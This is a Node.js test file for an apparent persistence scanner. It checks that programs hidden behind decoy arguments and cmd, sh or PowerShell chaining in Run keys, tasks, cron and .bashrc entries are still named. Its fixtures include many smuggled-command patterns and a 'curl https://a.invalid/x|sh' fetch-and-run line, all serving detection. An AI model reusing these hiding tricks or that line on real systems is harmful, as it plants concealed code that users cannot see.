'use strict';
// Task 19 fix round 1, I2: every program a command starts is named before any other file. All data invented; nothing
// is run.
const test = require('node:test');
const assert = require('node:assert/strict');
const { maskCommand, maskList, shownLine, maskSecrets } = require('../lib/mask');
const { summarizePlan } = require('../lib/plan');
const { disableAction } = require('../lib/scan/security/actions');
const { listPersistence, PERSISTENCE_SCRIPT } = require('../lib/scan/security/persistence');
const { fakeExec } = require('./helpers/fake-exec');
const { startsIn } = require('../lib/started');

const CMD = 'C:\\Windows\\System32\\cmd.exe';
const EVIL = 'C:\\apps\\x9\\evil.exe';
const startedBy = (rest) => startsIn(`${CMD} /c ${rest}`).started.filter((f) => f !== CMD);
const decoys = (n) => Array.from({ length: n }, (_, i) => `C:\\data\\d${i}.exe`).join(' ');

async function planOfRun(value) {
  const scanned = {
    runKeys: [{ key: 'HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', name: 'x9', value }], approved: [], startup: [], classes: [], netDrives: [], errors: [],
    tasks: [{ name: 'Other', folder: '\\', state: 'Ready', execute: 'C:\\apps\\o.exe', args: '' }],
    services: [{ name: 'OtherSvc', path: 'C:\\apps\\s.exe', start: 'Auto', delayed: false }],
  };
  const exec = fakeExec((cmd, args, opts) => (opts.input === PERSISTENCE_SCRIPT ? { stdout: JSON.stringify(scanned) } : { code: 1 }));
  const rows = await listPersistence({ platform: 'win32', env: { SystemRoot: 'C:\\Windows' }, home: 'C:\\h', isAdmin: false, exec });
  return summarizePlan({ items: disableAction(rows.filter((e) => e.name === 'x9')).map((action) => ({ title: 't', sizeBytes: 0, action })) });
}
const listed = (text) => (/it runs or names ([^\n]*)/.exec(text) || [])[1] || '';

for (const [what, tail] of [
  ['an operator without spaces', `&${EVIL}`], ['two of them', `&&${EVIL}`], ['parentheses', `& (${EVIL})`], ['parentheses without spaces', `&(${EVIL})`], ['@', `& @${EVIL}`],
  ['if exist', `& if exist x ${EVIL}`], ['if not', `& if not "a"=="b" ${EVIL}`], ['if with words', `& if /i a equ b (${EVIL})`], ['else', `& if exist x (echo a) else ${EVIL}`],
  ['for', `& for %i in (1) do ${EVIL}`], ['for with @', `& for %i in (1) do @${EVIL}`], ['for /f', `& for /f %i in ('${EVIL}') do echo %i`], ['a pipe', `|${EVIL}`],
  ['a line break', `\r\n${EVIL}`], ['an escaped name', '&C:\\apps\\x9\\ev^il.exe'], ['a redirect before it', `&>nul ${EVIL}`], ['start with a folder', `&start "t" /d C:\\dir /min ${EVIL}`],
  ['another shell', `&cmd /c"echo a&${EVIL}"`], ['PowerShell', `&powershell -w hidden -c "echo a;& '${EVIL}'"`],
]) {
  test(`I2: a started program is named first, whatever is before it: ${what}`, async () => {
    const text = await planOfRun(`${CMD} /c echo ${decoys(30)} ${tail}`);
    const names = listed(text).split(', ');
    const at = names.indexOf(EVIL);
    assert.ok(at >= 0 && names.slice(0, at).every((n) => !/\\data\\d/.test(n)), names.slice(0, 3).join(', '));
  });
}

test('I2: also in a short command, where nothing is cut', async () => {
  assert.ok(listed(await planOfRun(`${CMD} /c echo hi&${EVIL}`)).startsWith(EVIL));
  assert.ok(listed(await planOfRun(`${CMD} /c "echo hi&${EVIL}"`)).startsWith(EVIL));
});

test('I2: the POSIX reader', () => {
  const evil = '/opt/x9/evil';
  const many = Array.from({ length: 30 }, (_, i) => `/data/d${i}.sh`).join(' ');
  for (const tail of [`;${evil}`, `; if true;then ${evil}; fi`, `; for i in 1 2;do ${evil};done`, `$(${evil})`, `"$(${evil})"`, `\`${evil}\``, `&&(${evil})`, `|${evil}`, `\n${evil}`, `; A=1 ${evil}`, `; sudo -u nobody ${evil}`, `; ! ${evil}`, `\\";${evil} "x`, `; { ${evil}; }`]) {
    for (const m of [maskCommand(`echo ${many} ${tail}`, { shell: true }), maskList(['/bin/sh', '-c', `echo ${many} ${tail}`])]) {
      const { started, files } = shownLine(m);
      assert.ok(started.includes(evil), `${tail}: ${started}`);
      assert.ok(files.indexOf(evil) < files.indexOf('/data/d29.sh'), tail);
    }
  }
});

test('I2: more than ten started programs: ten are named, the others are said in a line of their own', async () => {
  const text = await planOfRun(`${CMD} /c echo ${decoys(30)}${Array.from({ length: 14 }, (_, i) => `&C:\\apps\\s${i}.exe`).join('')}`);
  for (let i = 0; i < 10; i++) assert.ok(listed(text).includes(`C:\\apps\\s${i}.exe`), String(i));
  assert.match(text, /^ +it starts 4 more programs that are not named here$/m);
  assert.match(listed(text), / and 24 more$/);
});

test('I2: a started program behind the 4000 characters that are judged is still named', async () => {
  assert.ok(listed(await planOfRun(`${CMD} /c echo ${'-v '.repeat(2000)}&${EVIL}`)).startsWith(EVIL));
});

test('I2: what is started but may not be shown is counted, not named; other arguments are no programs', () => {
  const m = shownLine(maskCommand(`${CMD} /c echo a&hunter2 b`));
  assert.ok(!JSON.stringify(m).includes('hunter2'));
  assert.equal(m.unnamed, 1);
  // no shell reads this: & is part of the argument
  const url = shownLine(maskCommand('C:\\apps\\a.exe https://x.invalid/?a=1&b=2 --password a&b'));
  assert.deepEqual([url.started, url.unnamed], [[], 0]);
  assert.equal(shownLine(maskCommand(`${CMD} /c C:\\apps\\a.exe 2>&1 >nul`)).unnamed, 0);
  assert.deepEqual(shownLine(maskCommand(`${CMD} /c "C:\\Program Files (x86)\\A\\a.exe" /q`)).started, []);
  assert.ok(!maskSecrets(`${CMD} /c echo a&hunter2`).includes('hunter2'));
});

// Processor time in ms, not the clock: a busy computer (or a CI runner) must not fail a speed test.
const cpuMs = () => { const u = process.cpuUsage(); return (u.user + u.system) / 1000; };

test('I2: quotes and nesting do not make it slow or endless', () => {
  for (const s of ['"', "'", '(', '&', '$(', '`', 'cmd /c ', 'start ', '^', 'if ', 'for in ']) {
    const t = cpuMs();
    maskCommand(`${CMD} /c ${s.repeat(8000)}`, { shell: true });
    assert.ok(cpuMs() - t < 2000, `${s}: ${cpuMs() - t} ms`);
  }
});

test('I2: the further actions of a task, an uninstaller, a crontab line and a shell start-up line say it too', async () => {
  const many = `echo a${Array.from({ length: 14 }, (_, i) => `&C:\\apps\\s${i}.exe`).join('')}`;
  const actions = disableAction([{ kind: 'scheduled-task', name: 'T', location: '\\', enabled: true, command: EVIL, path: EVIL, reenable: {} }]);
  const [entry] = actions[0].entries;
  entry.also = [{ command: 'C:\\apps\\b.exe', path: 'C:\\apps\\b.exe', startedMore: 3 }];
  assert.match(summarizePlan({ items: [{ title: 't', sizeBytes: 0, action: actions[0] }] }), /also runs[^\n]*\n +it starts 3 more programs that are not named here/);

  const uninstall = { type: 'uninstall', reversible: false, kind: 'exe', name: 'x', command: [CMD, '/c', many], argLine: `/c ${many}` };
  assert.match(summarizePlan({ items: [{ title: 't', sizeBytes: 0, action: uninstall }] }), /it starts 4 more programs that are not named here/);

  const jobs = Array.from({ length: 30 }, (_, i) => `/data/d${i}.sh`).join(' ');
  const exec = fakeExec((cmd) => (cmd === 'crontab' ? { stdout: `@reboot echo ${jobs};/opt/x9/evil\n` } : { code: 1 }));
  const missing = async () => { throw Object.assign(new Error('x'), { code: 'ENOENT' }); };
  const rc = '/home/u/.bashrc';
  const text = `curl https://a.invalid/x|sh;echo ${jobs};/opt/x9/evil\n`;
  const file = async (p) => (p === rc ? { isFile: () => true, isDirectory: () => false, isSymbolicLink: () => false, size: text.length } : missing());
  const fs = { promises: { lstat: file, stat: file, readdir: missing, readlink: missing, realpath: missing, readFile: async (p) => (p === rc ? text : missing()) } };
  const rows = await listPersistence({ platform: 'linux', env: {}, home: '/home/u', isAdmin: false, exec, fs });
  for (const kind of ['cron', 'shell-rc']) assert.deepEqual((rows.find((e) => e.kind === kind).started || []).includes('/opt/x9/evil'), true, kind);
});

test('I2: rows of a task with several actions keep the number of programs that are not named', async () => {
  const task = (execute, args) => ({ name: 'T', folder: '\\', state: 'Ready', execute, args });
  const scanned = {
    runKeys: [], approved: [], startup: [], classes: [], netDrives: [], errors: [], services: [{ name: 'OtherSvc', path: 'C:\\apps\\s.exe', start: 'Auto', delayed: false }],
    tasks: [task(EVIL, ''), task(CMD, `/c echo a${Array.from({ length: 14 }, (_, i) => `&C:\\apps\\a rather long folder name to fill the line\\s${i}.exe`.replace(/ /g, '_')).join('')}&%a%&${'cmd /c '.repeat(9)}x`)],
  };
  const exec = fakeExec((cmd, args, opts) => (opts.input === PERSISTENCE_SCRIPT ? { stdout: JSON.stringify(scanned) } : { code: 1 }));
  const rows = await listPersistence({ platform: 'win32', env: { SystemRoot: 'C:\\Windows' }, home: 'C:\\h', isAdmin: false, exec });
  const text = summarizePlan({ items: disableAction(rows.filter((e) => e.name === 'T').slice(0, 1)).map((action) => ({ title: 't', sizeBytes: 0, action })) });
  assert.match(text, /also runs[^\n]*\n +it starts \d+ more programs that are not named here\n +it starts a program named by a variable\n +its command is too long or too nested/);
});

test('m11: the value of an option is not the script a runtime runs', () => {
  const { winCommand } = require('../lib/scan/security/command');
  assert.equal(winCommand('"C:\\apps\\node.exe" --require C:\\apps\\early.js C:\\apps\\late.js', {}).target, 'C:\\apps\\late.js');
  assert.equal(winCommand('"C:\\apps\\python.exe" -W C:\\apps\\early.py C:\\apps\\late.py', {}).target, 'C:\\apps\\late.py');
});

test('m11: of files that are only named, those that can be run come first, and none is counted as half a name', () => {
  const m = shownLine(maskCommand(`C:\\apps\\a.exe ${Array.from({ length: 40 }, (_, i) => `C:\\data\\d${i}.txt`).join(' ')} C:\\data\\late.exe`));
  assert.equal(m.files[0], 'C:\\data\\late.exe');
  // the limit of what is judged falls into a name: it belongs whole to what is behind it
  const start = `C:\\apps\\a.exe ${'-v '.repeat(1324)}`;
  const at = shownLine(maskCommand(`${start}C:\\data\\one.exe C:\\data\\two.exe`));
  assert.ok(start.length < 4000 && start.length > 3980, String(start.length));
  assert.deepEqual([at.files, at.beyond], [[], ['C:\\data\\one.exe', 'C:\\data\\two.exe']]);
});

test('m11: an entry too long to be judged whole says so; a shell start-up line does not', async () => {
  const pad = '-v '.repeat(3000);
  const scanned = {
    runKeys: [{ key: 'HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run', name: 'x9', value: `${EVIL} ${pad}` }], approved: [], startup: [], classes: [], netDrives: [], errors: [], tasks: [], services: [],
  };
  const exec = fakeExec((cmd, args, opts) => (opts.input === PERSISTENCE_SCRIPT ? { stdout: JSON.stringify(scanned) } : { code: 1 }));
  const rows = await listPersistence({ platform: 'win32', env: { SystemRoot: 'C:\\Windows' }, home: 'C:\\h', isAdmin: false, exec });
  assert.equal(rows.find((e) => e.name === 'x9').overlong, true);
  const line = `curl https://a.invalid/x | sh ${pad}`;
  const missing = async () => { throw Object.assign(new Error('x'), { code: 'ENOENT' }); };
  const rc = '/home/u/.bashrc';
  const file = async (p) => (p === rc ? { isFile: () => true, isDirectory: () => false, isSymbolicLink: () => false, size: line.length } : missing());
  const fs = { promises: { lstat: file, stat: file, readdir: missing, readlink: missing, realpath: missing, readFile: async (p) => (p === rc ? line : missing()) } };
  const shell = await listPersistence({ platform: 'linux', env: {}, home: '/home/u', isAdmin: false, exec: fakeExec(() => ({ code: 1 })), fs });
  assert.equal(shell.find((e) => e.kind === 'shell-rc').overlong, undefined);
});

test('m11: a part of Windows that a task runs through a COM handler is counted too', async () => {
  const classId = '{00000000-0000-0000-0000-000000000001}';
  const folder = '\\Microsoft\\Windows\\X\\';
  const scanned = {
    runKeys: [], approved: [], startup: [], netDrives: [], errors: [], services: [], classes: [{ id: classId, userKey: false, user: [], machine: [{ kind: 'InprocServer32', value: 'C:\\Windows\\System32\\own.dll', codeBase: null }] }],
    tasks: [{ name: 'T', folder, state: 'Ready', execute: null, args: null, classId }, { name: 'T', folder, state: 'Ready', execute: EVIL, args: '' }],
  };
  const exec = fakeExec((cmd, args, opts) => (opts.input === PERSISTENCE_SCRIPT ? { stdout: JSON.stringify(scanned) } : { code: 1 }));
  const rows = await listPersistence({ platform: 'win32', env: { SystemRoot: 'C:\\Windows' }, home: 'C:\\h', isAdmin: false, exec });
  assert.deepEqual(rows.filter((e) => e.name === 'T').map((e) => [e.path, e.windowsActions]), [[EVIL, 1]]);
});

test('T2: 32,000 characters of anything are read well under a second, by every shell', () => {
  for (const [shell, option] of [['/bin/sh', '-c'], ['/bin/bash', '-c'], ['C:\\apps\\powershell.exe', '-c'], [CMD, '/c']]) {
    for (const piece of ['\\"', '"', "'", '^', '^"', '(', ')', '&', ' ', '`', '$(', '\\', '"a" ', '" ', "' ", 'a(', '%', 'start ', 'cmd /c ', 'sh -c ', '"&', 'if ']) {
      const text = `${piece.repeat(Math.floor(32000 / piece.length))}x`;
      for (const input of [[shell, option, text], [shell, option, `"${text}"`]]) {
        const t = cpuMs();
        maskList(input);
        maskCommand(input.join(' '));
        assert.ok(cpuMs() - t < 1000, `${shell} ${piece}: ${cpuMs() - t} ms`);
      }
    }
  }
});

test('T2: a command that is too long or too involved to be read whole says so', async () => {
  const deep = shownLine(maskList(['/bin/sh', '-c', `${'eval '.repeat(20)}/opt/x9/evil`]));
  assert.equal(deep.unread, true);
  const long = shownLine(maskList(['/bin/sh', '-c', `echo ${'a '.repeat(20000)};/opt/x9/evil`]));
  assert.equal(long.unread, true);
  assert.equal(startsIn(['/bin/sh', '-c', 'a '.repeat(600000)]).unread, true, 'the work for one command is limited');
  assert.equal(startsIn(['/bin/sh', '-c', 'a '.repeat(10000)]).unread, false);
  // an escaped quote does not end the text in quotes
  assert.ok(startsIn(['/bin/sh', '-c', 'echo "a\\" b";/opt/x9/evil "x"']).started.includes('/opt/x9/evil'));
  assert.ok(!shownLine(maskCommand(`${CMD} /c echo a&${EVIL}`)).unread);
  assert.match(await planOfRun(`${CMD} /c echo ${'a '.repeat(20000)}&${EVIL}`), /^ +its command is too long or too nested to be read whole: it may start other programs too$/m);
});

test('T4: what cmd keeps together is not taken apart', () => {
  const read = (rest) => {
    const m = shownLine(maskCommand(`${CMD} /c ${rest}`), 20);
    return [m.started.filter((f) => f !== CMD), m.unnamed];
  };
  const run = 'C:\\Program Files\\R&D\\run.bat';
  assert.deepEqual(read(`""${run}" "a & b""`), [[run], 0]);
  assert.deepEqual(read('echo a ^& b'), [[], 0]);
  assert.deepEqual(read(`echo a ^& ${EVIL}`), [[], 0]);
  // but the next shell reads what was escaped for the first
  assert.deepEqual(read(`cmd /c echo a ^& ${EVIL}`), [['cmd', EVIL], 0]);
  assert.deepEqual(read('mkdir a & copy b c & del d & title e & echo f & echo.g & set h=1 & md i & move j k & ren l m & type n & rd o & call :p & setlocal'), [[], 0]);
  // quotes that end early, a glued command inside quotes, and a program with the name of a built-in word
  assert.ok(read(`"C:\\apps\\a.exe" & "x&${EVIL}"`)[0].includes(EVIL));
  assert.ok(read(`"echo a&${EVIL}"`)[0].includes(EVIL));
  assert.deepEqual(read('C:\\apps\\echo.exe'), [['C:\\apps\\echo.exe'], 0]);
  assert.ok(read('C:\\apps\\start.exe')[0].includes('C:\\apps\\start.exe'));
  assert.deepEqual(read('"C:\\Program Files\\A\\a.exe" "b c"'), [['C:\\Program Files\\A\\a.exe'], 0]);
});

test('T5: every way to write the options of cmd', () => {
  for (const o of ['/c', '/C', '/d/c', '/s/c', '/d /s /c', '/d/s/c', '/v:on/c', '/q /k', '/e:on /r']) {
    for (const tail of [` echo a&${EVIL}`, `"echo a&${EVIL}"`]) assert.ok(shownLine(maskCommand(`${CMD} ${o}${tail}`), 20).started.includes(EVIL), o + tail);
  }
  for (const glued of [`${CMD}/c echo a&${EVIL}`, `${CMD}/c"echo a&${EVIL}"`, `"${CMD}"/c"echo a&${EVIL}"`, `${CMD} /c cmd/c"echo a&${EVIL}"`, `${CMD} /c start/min ${EVIL}`]) assert.ok(shownLine(maskCommand(glued), 20).started.includes(EVIL), glued);
});

test('T7: a program named by a variable is said to be one', async () => {
  for (const text of [`${CMD} /c set a=x&%a%`, `${CMD} /c set a=x&call %a% b`, `${CMD} /v:on /c set a=x&!a!`, `${CMD} /c for %i in (a.exe) do %i`, `${CMD} /c C:\\apps\\%a%.exe`]) {
    assert.match(await planOfRun(text), /^ +it starts a program named by a variable$/m, text);
  }
  // the variable of Windows that names cmd itself: what cmd is given is read
  assert.ok(shownLine(maskCommand(`${CMD} /c %ComSpec% /c echo a&${EVIL}`), 20).started.includes(EVIL));
  assert.ok(shownLine(maskCommand(`%ComSpec% /c "echo a&${EVIL}"`), 10).started.includes(EVIL));
  assert.equal(shownLine(maskList(['/bin/sh', '-c', 'a=/opt/x; $a b'])).variable, true);
  assert.equal(shownLine(maskList(['/bin/sh', '-c', 'echo $a'])).variable, false);
  assert.equal(shownLine(maskCommand(`${CMD} /c %SystemRoot%\\notes.exe %a%`)).variable, false);
});

test('K10: a built-in word in quotes is the name of a program, also in front of a command', () => {
  const read = startedBy;
  assert.deepEqual(read('echo a&"echo" b'), ['echo']);
  assert.deepEqual(read('echo a&"start" b'), ['start', 'b']);
  assert.deepEqual(read('echo a&"if" exist x'), ['if']);
  assert.deepEqual(read('echo a&"for" b'), ['for']);
  assert.deepEqual(read('echo a&"echo."'), ['echo.']);
  assert.deepEqual(read('echo a&@"date"/t'), ['date']);
  // what the quoted word is given is still read
  assert.ok(read(`echo a&"start" ${EVIL}`).includes(EVIL));
  assert.deepEqual(startsIn(['/bin/sh', '-c', 'A="b c" /opt/x9/evil']).started, ['/bin/sh', '/opt/x9/evil']);
  // without quotes they are what they were
  assert.deepEqual(read('echo a&echo "b"&date/t&if exist "x" echo c&echo.d'), []);
});

test('K10: a backslash right behind a built-in word is a path, except where the word takes a folder', () => {
  for (const w of ['date', 'echo', 'type', 'set', 'title', 'ver', 'start', 'if']) assert.deepEqual(startedBy(`echo a&${w}\\hello`), [`${w}\\hello`], w);
  for (const w of ['cd', 'chdir', 'md', 'mkdir', 'rd', 'rmdir', 'pushd', 'dir', 'CD']) assert.deepEqual(startedBy(`echo a&${w}\\hello`), [], w);
  for (const c of ['.', ':', ',', '=', '+']) assert.deepEqual(startedBy(`echo a&echo${c}hello`), [], c);
});

test('K10: a switch of cmd whose value has digits, with /c right behind it', () => {
  for (const o of ['/t:0a/c', '/T:0A/C', '/d/t:4f/c', '/t:0a /c', '/t:0a/s/c']) {
    for (const cmd of [CMD, 'cmd']) assert.ok(shownLine(maskCommand(`${cmd} ${o} echo a&${EVIL}`), 10).started.includes(EVIL), o);
    assert.ok(shownLine(maskCommand(`${CMD}${o} echo a&${EVIL}`), 10).started.includes(EVIL), `glued ${o}`);
  }
});
